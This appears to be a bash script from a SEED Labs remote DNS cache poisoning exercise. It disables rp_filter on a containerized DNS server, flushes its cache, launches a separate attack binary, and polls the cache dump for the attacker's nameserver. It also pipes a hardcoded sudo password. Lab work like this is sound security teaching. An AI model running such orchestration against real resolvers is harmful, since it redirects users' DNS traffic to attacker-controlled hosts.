#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
echo "=== ???? rp_filter ? iptables"
c local-dns-server-10.9.0.53 sysctl net.ipv4.conf.all.rp_filter net.ipv4.conf.eth0.rp_filter
c local-dns-server-10.9.0.53 iptables -S 2>/dev/null | head -10

echo "=== ?? rp_filter"
c local-dns-server-10.9.0.53 sysctl -w net.ipv4.conf.all.rp_filter=0
c local-dns-server-10.9.0.53 sysctl -w net.ipv4.conf.eth0.rp_filter=0
c local-dns-server-10.9.0.53 sysctl -w net.ipv4.conf.default.rp_filter=0

cd /home/seed/lab13/remote/volumes || exit 1
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
c seed-attacker pkill -f attack 2>/dev/null
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 60 ./attack $IFACE
for i in $(seq 1 6); do
  sleep 10
  c local-dns-server-10.9.0.53 rndc dumpdb -cache > /dev/null 2>&1
  n=$(c local-dns-server-10.9.0.53 grep -c "ns.attacker32.com" /var/cache/bind/dump.db)
  echo "t=${i}0s hits=$n"
  [ "$n" != "0" ] && break
done
c seed-attacker pkill -f attack 2>/dev/null
echo "--- ??"
c user-10.9.0.5 dig www.example.com +short
c user-10.9.0.5 dig mail.example.com +short
echo "=== DONE"